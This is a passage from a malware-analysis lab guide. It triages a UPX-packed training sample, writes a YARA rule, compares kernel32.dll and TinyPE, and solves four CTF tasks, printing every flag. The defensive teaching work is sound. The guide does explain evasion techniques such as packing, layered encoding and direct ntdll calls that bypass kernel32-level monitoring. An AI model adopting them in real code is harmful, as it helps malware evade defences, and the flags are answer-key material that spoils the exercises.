The **Memory** tab shows the image of `Invoice_Nov2026.exe` loaded at address 0x7ff65f3b0000 with `WCX` protection (write-copy and execute), a consequence of the RWX sections. **Options → Strings** searches the process memory for strings. In the run used for these screenshots, `INV-7731-ATHENS` was found at 0x7ff65f3ba0c0, that is RVA 0xA0C0, inside the `.rdata` of the unpacked file. On disk the string is compressed, but in memory the stub has already decompressed it. This is why memory analysis (Lab 08) bypasses packers. Because of ASLR the base address differs between systems and usually changes after each reboot, while the RVA stays the same.

### Results for the sample

| Question | Answer and evidence |
|---|---|
| What is it? | PE32+ (x64) console program, MinGW, packed with UPX 5.31 (DIE, pefile) |
| When was it compiled? | 2026-11-23 03:14:07 UTC (FILE_HEADER.TimeDateStamp) |
| How does it masquerade? | Invoice file name, Adobe CompanyName without a signature, OriginalFilename `syncsvc.exe` |
| Network indicators | `cdn-invoice-update.example`, `/api/v2/beacon.php`, User-Agent `InvoiceSync/2.1` |
| Host indicators | Mutex `INV-7731-SYNC`, Run value `InvoiceSync`, `%APPDATA%\InvoiceSync\syncsvc.exe` |
| Proven capabilities | Mutex creation, reading the computer name, waiting (imports, System Informer) |
| Unproven | Persistence and C2 communication: present only as strings, without matching imports |

A YARA rule for hunting the sample on other workstations has to combine structure and content, because the strings are invisible in the packed file:

```yara
rule DFIR101_InvoiceSync_UPX
{
    meta:
        description = "Training sample Invoice_Nov2026.exe (UPX-packed InvoiceSync)"
    strings:
        $upx  = "UPX!"
        $ver1 = "syncsvc.exe" wide
        $ver2 = "InvoiceSync" wide
    condition:
        uint16(0) == 0x5A4D and $upx and all of ($ver*)
}
```

The rule relies on the version info (UTF-16, hence `wide`), which stays uncompressed, and not on the URL, which is hidden inside the compressed data.

## Part 2: kernel32.dll, a legitimate PE as a reference

To recognise the abnormal we need to know the normal. `kernel32.dll` is one of the most important DLLs in Windows: it exports the functions that almost every program uses and that we see in the imports of every sample.

```powershell
copy C:\Windows\System32\kernel32.dll .
python pe_triage.py kernel32.dll hdr exp sig
diec kernel32.dll
```

![pe pefile kernel32](files/images/pe_pefile_kernel32.png)

![pe die kernel32](files/images/pe_die_kernel32.png)

Compared with the packed sample:

- **Sections:** seven, with the usual names, entropy up to 6.35, and no section is writable and executable at the same time.
- **CheckSum:** the header value (`0xce524`) matches the computed one.
- **Authenticode signature:** the security directory is `0x41a0` bytes. DIE identifies it as `Sign tool: Windows Authenticode (2.0) [PKCS #7]` and shows it as the overlay `Certificate: WinAuth`.
- **Exports:** 1671 functions, of which 206 are **forwarded**: they are not implemented in kernel32 but redirected elsewhere, mainly to `NTDLL` (76) and `kernelbase` (50). For example, `HeapAlloc` is forwarded to `NTDLL.RtlAllocateHeap`, while `VirtualAlloc` and `WriteProcessMemory` have their own address (RVA).
- **TimeDateStamp in 2091:** this is neither a mistake nor a sign of tampering. Microsoft uses **reproducible builds**, where the field holds a hash of the content instead of a date. DIE confirms it with the `REPRO` debug entry. For such files the compile time cannot be read from the header.

![pe die kernel32 exports](files/images/pe_die_kernel32_exports.png)

In 010 Editor, `EXE.bt` parses every structure, among them the green **Rich header** at offset 0x80. It is the fingerprint of the Microsoft toolchain and is absent from files compiled with MinGW, such as our sample.

![pe 010 kernel32](files/images/pe_010_kernel32.png)

> 📚 **Why forwarded exports matter:** When a sample imports `HeapAlloc` from kernel32, the code that actually runs belongs to ntdll. A hook or breakpoint placed only in kernel32 will not catch it. Conversely, malware that calls ntdll functions directly (e.g. `NtAllocateVirtualMemory`) bypasses monitoring done at the kernel32 level.

## Part 3: TinyPE, when headers overlap

`TinyPE.exe` (97 bytes) comes from the [corkami/pocs](https://github.com/corkami/pocs/tree/master/PE) collection and is based on Alexander Sotirov's "Tiny PE" work, which the pefile README also cites. It is a minimal PE that returns exit code 42. It runs only on Windows XP, but its static analysis is an excellent exercise in how tools read the PE format.

```powershell
python pe_triage.py TinyPE.exe warn hdr
diec TinyPE.exe
```

![pe pefile tinype](files/images/pe_pefile_tinype.png)

The findings:

1. **`e_lfanew = 0x4`:** the NT header starts at offset 4, inside the DOS header. The two headers overlap. In a normal PE `e_lfanew` points past the DOS stub (0x80 in our sample, 0xE8 in kernel32).
2. **`NumberOfSections = 0`:** there is no section at all. The XP loader maps the whole file as a single block.
3. **`AddressOfEntryPoint = 0xC`, inside the headers:** execution starts at byte 12 of the file.
4. **`TimeDateStamp = 0xC3582A6A`:** offsets 0xC to 0xF hold the bytes `6A 2A 58 C3`, that is the code `push 0x2A`, `pop eax`, `ret`. The "timestamp" in 2073 is actually the program, which returns 0x2A = 42.
5. **pefile warnings:** a corrupt optional header (the file ends before the header does) and `SizeOfHeaders is smaller than AddressOfEntryPoint: this file cannot run under Windows 8`.

![pe die tinype](files/images/pe_die_tinype.png)

![pe die tinype header](files/images/pe_die_tinype_header.png)

DIE finds no compiler (`Unknown`) and reports the heuristics `Missing DOS + No IAT + Zero linker version` and `Strange overlay`. The FILE_HEADER view shows `SizeOfOptionalHeader = 0`, and in the hex view the bytes `6a 2a 58 c3` sit inside the structure.

The `EXE.bt` template of 010 Editor shows `DosHeader` (0h–40h) and `NtHeader` starting at 4h, inside `DosHeader`, and stops with a read error (`ERROR Line 1235: Error on read file`), because the file ends before the structures it expects:

![pe 010 tinype](files/images/pe_010_tinype.png)

> 📚 **What we learn:** Every tool implements its own reading of the PE format, and the Windows loader is more tolerant than any of them. Malware exploits this gap: a file that breaks an antivirus parser may still run normally. When tools disagree (pefile warns, DIE guesses, the template fails), the disagreement is itself a finding to record.

## Part 4: Analysing the exercises with Cutter, Ghidra and IDA

The three ELF files in `tasks` are not stripped, so the function names (`main`, `hmmm`, `do_shenanigans`) are preserved. The fourth sample is a Python script.

**Cutter:** `cutter.exe -A 1 C:\Lab07\tasks\task2` opens the file with automatic analysis (`aaa`). Select a function in the **Functions** list and use the **Disassembly**, **Graph** and **Decompiler** tabs at the bottom.

**Ghidra:** **File → New Project**, **File → Import File**, double-click the file to open the CodeBrowser and answer **Yes** to auto-analysis. Select the function under **Symbol Tree → Functions** and the decompiler appears on the right. For batch analysis without the GUI, Ghidra provides `analyzeHeadless`. The script [DecompileToFile.java](files/pe/ghidra_scripts/DecompileToFile.java) prints the C code of the requested functions:

```powershell
$env:JAVA_HOME = "C:\Lab07\tools\jdk25\jdk-25.0.5.1+2"
C:\Lab07\tools\ghidra_12.2_PUBLIC\support\analyzeHeadless.bat C:\Lab07\ghidra_proj Lab07 `
    -import C:\Lab07\tasks\task2 -scriptPath C:\Lab07\ghidra_scripts `
    -postScript DecompileToFile.java main hmmm -deleteProject
```

**IDA Free:** after free registration at [my.hex-rays.com](https://my.hex-rays.com/), open the file, select the function in the **Functions** window and press **F5** for the cloud decompiler. The concepts (functions, cross-references, pseudocode) are the same as in Ghidra.

### task1: the flag that is never printed

![re cutter task1 strings](files/images/re_cutter_task1_strings.png)

Cutter's **Strings** tab lists only the strings of the data sections (`Enter a number:`, `You entered: %d`) and **not** the flag. The flag is a stack string inside the code (`.text`), like the command in `main` in the static analysis above. Only `strings` or the **Show Raw Strings** option finds it.

![re cutter task1 decompiler](files/images/re_cutter_task1_decompiler.png)

![re ghidra task1](files/images/re_ghidra_task1.png)

Ghidra's decompiler shows the array `local_3c[8]`: the first element receives the user's number and elements 1 to 7 hold the constants `0x67616c66`, `0x6d30737b`, … In little-endian these constants spell `flag{s0m3_susp1c10us_str1ng}`. The program, however, prints only the number. The flag sits in memory but is never used: it is the "easy" rabbit hole that a first look at the strings reveals.

### task2: three magic numbers and XOR

![re cutter task2 graph](files/images/re_cutter_task2_graph.png)

The **Graph** view of `hmmm` shows three consecutive checks. Each block ends in a comparison (`cmp eax, 0x17`, `cmp eax, 0x539`, `cmp eax, 0xfc`) and a branch to the message "Sorry, incorrect number.".

![re cutter task2 main](files/images/re_cutter_task2_main.png)

![re ghidra task2](files/images/re_ghidra_task2.png)

`main` stores 22 encrypted bytes on the stack and calls `hmmm`. Ghidra's decompiler makes the logic clear: the correct numbers are **23** (0x17), **1337** (0x539) and **252** (0xFC), and the last one is used as the XOR key for every byte (`local_20[i] ^ (byte)local_24`). We do not even need to run the program: XOR-ing the bytes with 0xFC gives `flag{sup3r_s1mpl3_x0r}`.

### task3: the flag that is printed by half

![re cutter task3 decompiler](files/images/re_cutter_task3_decompiler.png)

![re ghidra task3](files/images/re_ghidra_task3.png)

Cutter's jsdec produces hard-to-read output with dozens of local variables. Ghidra recognises the structure: `builtin_strncpy` writes the alphabet `abcdefghijklmnopqrstuvwxyz0123456789{}_` and the array `local_b8` holds 29 indices into it. The loop, however, stops at `local_bc < 0xf`, so it prints only the first **15** characters (`flag{r3v3rs2_2n`). A dynamic run would give half a flag. Only a static reading of the whole array gives the full `flag{r3v3rs2_2ng0n22r0ng_0z0}`.

> 📚 **What we learn:** task3 shows why dynamic analysis is not enough. The code contains data that no execution path uses, and such data is often the most interesting: configuration, fallback servers, features that switch on only under certain conditions.

### task4: the real malware

`task4.py` is the only sample that behaves like malware: it runs hidden code in several stages. We analyse it by removing one layer at a time, **without ever calling `exec`, `eval` or `os.system`**:

1. **Stage 1:** two hex strings (`m`, `a`) are joined, converted to bytes and decompressed with `zlib`. The result is passed to `exec`.
2. **Stage 2:** four variables (`magic`, `love`, `god`, `destiny`). The second and fourth are decoded with ROT13 (`joy = 'rot13'`, written as `\x` escapes to stay hidden). Joined together they form Base64.
3. **Stage 3:** code that asks for a password and, if it is correct, decrypts a 48-byte ciphertext with **AES-128-ECB** and the key `sup3r_s3cr3t_k3y`, then passes the result to `os.system`.
4. **Stage 4:** the decryption yields the command `echo "flag{4_m3d10cr3_m4lw4r3_ch4ll3nge}"` and 7 bytes of PKCS#7 padding.

The script [lab07_decode.py](files/pe/lab07_decode.py) performs the whole decoding statically and repeats the task1 to task3 calculations with the decompiler constants:

```powershell
python -m pip install pycryptodome
python lab07_decode.py task1
python lab07_decode.py task2
python lab07_decode.py task3
python lab07_decode.py task4 tasks\task4.py
```

![re decode flags](files/images/re_decode_flags.png)

| Sample | Hiding technique | How it was found | Flag |
|---|---|---|---|
| task1 | Stack string that is never used | strings, decompiler | `flag{s0m3_susp1c10us_str1ng}` |
| task2 | XOR with a key supplied by the user | Graph, decompiler | `flag{sup3r_s1mpl3_x0r}` |
| task3 | Index array, loop that prints only 15 characters | Decompiler (Ghidra) | `flag{r3v3rs2_2ng0n22r0ng_0z0}` |
| task4 | zlib, ROT13, Base64, AES-ECB, execution with `os.system` | Static removal of layers | `flag{4_m3d10cr3_m4lw4r3_ch4ll3nge}` |

## Conclusions of the static analysis

1. **Structure before signatures.** UPX was identified by a signature but confirmed by six independent structural features (RawSize 0, RWX, entry point, entropy, minimal imports, zero checksum). A modified packer would evade the signature, not the structure.
2. **Metadata is checked, not trusted.** The "Adobe" of the version info was disproved by the missing signature, and `OriginalFilename` revealed the rename.
3. **Strings and imports answer different questions.** Strings show what the sample *is configured* to do, imports what it *can* do. The gap between them in our sample (a URL without network functions) is a finding that needs code analysis.
4. **The legitimate as a yardstick.** kernel32.dll showed what a normal PE looks like and that an "absurd" timestamp can have a legitimate explanation (reproducible builds).
5. **Tools disagree.** TinyPE broke the 010 Editor template, confused the DIE heuristics and triggered pefile warnings. Always use at least two tools.
6. **Static analysis sees what never runs.** task1 and task3 hide data in code that does not use it, and task4 was fully analysed without executing a single line.
7. **Dynamic analysis confirms, it does not replace.** System Informer confirmed the mutex and the false publisher within seconds, after static analysis had already shown what to look for.

# Scenario: Case "FIVE/NINE", malware analysis (Mr. Robot)

The Mr. Robot case from [Lab 06](../Lab%2006/MrRobot/README.md) continues here as a standalone malware-analysis scenario. You analyse the case's two executables, `fuxsocy_cfg.exe` from the "ROBOT" USB stick and `svchost32.exe` from server CS30, with Detect It Easy, pefile, UPX, 010 Editor, Cutter, Ghidra and System Informer, and answer eight exercises that link the code to the Lab 06 evidence.

- Walkthrough and exercises: [MrRobot/README.md](MrRobot/README.md)
- PDF: [Lab07_MrRobot_Malware_Analysis_EN.pdf](MrRobot/Lab07_MrRobot_Malware_Analysis_EN.pdf)

# Conclusion

In conclusion, we have explored the basics of malware analysis and studied how to conduct static analysis and dynamic analysis using some basic techniques. However, it is important to note that there are a ton of other tools available that could have been used, such as:

- [Ghidra](https://ghidra-sre.org/)
- [Radare2](https://rada.re/n/)
- [IDA](https://hex-rays.com/ida-free/)
- [GDB](https://sourceware.org/gdb/)
- [Procmon](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [Process Hacker](https://processhacker.sourceforge.io/)

These tools have various features that can aid in malware analysis and provide deeper insights into the behavior of malicious software. For instance, Ghidra is a powerful reverse engineering tool that can be used to disassemble and decompile binaries. Radare2 is an open-source reverse engineering framework that supports multiple architectures and file formats. IDA is a popular disassembler and debugger that offers advanced features such as cross-references and function signatures. GDB is a widely used debugger for Linux systems that allows for low-level debugging of running programs. Procmon and Process Hacker can be used to monitor system activity in real-time, making it useful for detecting malware that attempts to hide its activity.

While we have only scratched the surface of malware analysis in this lab, it's important to note that there are many more advanced tools and methodologies out there that you can explore.

# Exercises

You work for a financial institution that has just been hit by a malware. Rumors suggest that the attacker left 4 different malware on the system, but only one of them is real, while the others are designed as rabbit holes to waste your time.

Luckily, the first responding team was able to collect all 4 samples. Your task is to analyze each of the 4 malware samples and extract any useful information out of them (preferably a flag).

The 4 files that you have to analyze are available at [https://github.com/vonderchild/digital-forensics-lab/blob/main/Lab 07/files/tasks](https://github.com/vonderchild/digital-forensics-lab/blob/main/Lab%2007/files/tasks).

> 💡 **Tip for the initial analysis:** start triaging all 4 samples with PE Analyzer: **Scan folder** on the `tasks` folder, then Summary, Strings & IOCs and the Entropy map for each one. Don't stop at whatever the strings show at first glance: an "easy" finding may be exactly the rabbit hole.
>
> For example, `task4.py` is a Python script, not an executable, but the tool reads it just fine:
>
> ![peanalyzer7](files/images/peanalyzer7.png)
>
> Its entropy is flat at ~4.3 across the whole file. The data is written in hexadecimal, with 16 possible characters (`0-9a-f`), so its entropy cannot exceed 4 bits per character, even if compressed or encrypted data hides underneath. Hex encoding "hides" high entropy. Read the code to see what happens to that data **before** the `exec` call, and **do not run it** to find out.
## Extension Exercises: Malicious Documents

Answer using **only hash or IP lookups** on VirusTotal and Joe Sandbox (**Results** → search), and PE Analyzer on `main`. For each answer, note which tab or section of the report you found it in.

- RTF: `9681ef910820d553e4cd54286f8893850a3a57a29df7114c6a6b0d89362ff326`
- OneNote: `a870d31caea7f6925f41b581b98c35b162738034d5d86c0c27c5a8d78404e860`

1. What is the RTF's MD5, under which file name did it circulate, and what is its real format? When was it first seen "in the wild"?
2. How many engines detect the RTF and which CVEs do its tags list? Which builder name appears in a vendor detection and in a YARA rule?
3. On which OS and Office version did the RTF run in Joe Sandbox? What score and verdict did it get?
4. In the Joe Sandbox process tree: which process is the parent of `rundll32.exe`, with which PID, and what is the full `rundll32` command line?
5. Which two YARA rules matched the original RTF, and who wrote them?
6. Which file was written to `%TEMP%`? What are its size and entropy, and why is its extension misleading?
7. Which IP address and port did `rundll32` connect to? Which ASN does it belong to, and which country do VirusTotal and Joe Sandbox give?
8. VirusTotal → Relations for the RTF lists other IPs and domains too. Which are they, and why don't we report them as IOCs?
9. Which MITRE ATT&CK techniques does VirusTotal (Behavior) list under the Execution tactic for the RTF?
10. Which malware family does VirusTotal attribute to the OneNote file? How many files does it contain, and which has the most detections?
11. What do the TrID and Magika fields say about the OneNote file, and why do they differ?
12. Search Joe Sandbox for the OneNote SHA-256. What do you find? Which IOC from the post leads you to a related analysis, and what is its ID?
13. What verdict does that related analysis have, and why? How does its payload differ from the one in the post?
14. In PE Analyzer for `main`: why is the risk score 0? At which offset is "onfu -p H", and which two bytes precede the constant?

## Extension Exercises: PE File Analysis (invoice scenario)

Continue the investigation of the PE extension scenario. Use `Invoice_Nov2026.exe` and the `kernel32.dll` of your own system, with pefile (`pe_triage.py`), Detect It Easy, 010 Editor, UPX and System Informer. For each answer give the exact value and the tool or file structure it comes from.

1. **Packer and proof.** Which packer and which version were used? Name three structural features from the pefile output that prove packing independently of the DIE signature (section, RawSize/VirtSize, entropy, entry-point section, number of imports). Why should an analyst not rely only on the names `UPX0`/`UPX1`?
2. **Compile time.** What is the compile date and time of the sample in UTC? Why does DIE display a different time? What is the value of the same field in the `kernel32.dll` of your system, and why can it not be used as a compile date?
3. **Network indicators.** After unpacking, what is the full C2 URL and what is the User-Agent? What is the SHA-256 of the file that `upx -d` produced on your system, and why does the report record the hash of the original sample as the IOC? Write a search query for the company's proxy logs.
4. **Persistence and capabilities.** Which registry key, value and copy path do the strings describe? Check whether the imports of the unpacked file contain functions that would implement this mechanism. Based on the result, can you claim that the sample installs persistence? What would you check in the code with Ghidra before concluding?
5. **Mutex.** Which mutex does the sample create? Give the name as it appears in the file's string and as it appears in the Handles tab of System Informer, and explain the difference. How would you use the mutex to find infected workstations on the company network?
6. **Masquerading.** Record three elements that show the file pretends to be something else, with the evidence for each (file name, version info fields, signature status in System Informer). Which element of `kernel32.dll`, visible in pefile, DIE and 010 Editor, proves its authenticity and is missing from the sample?
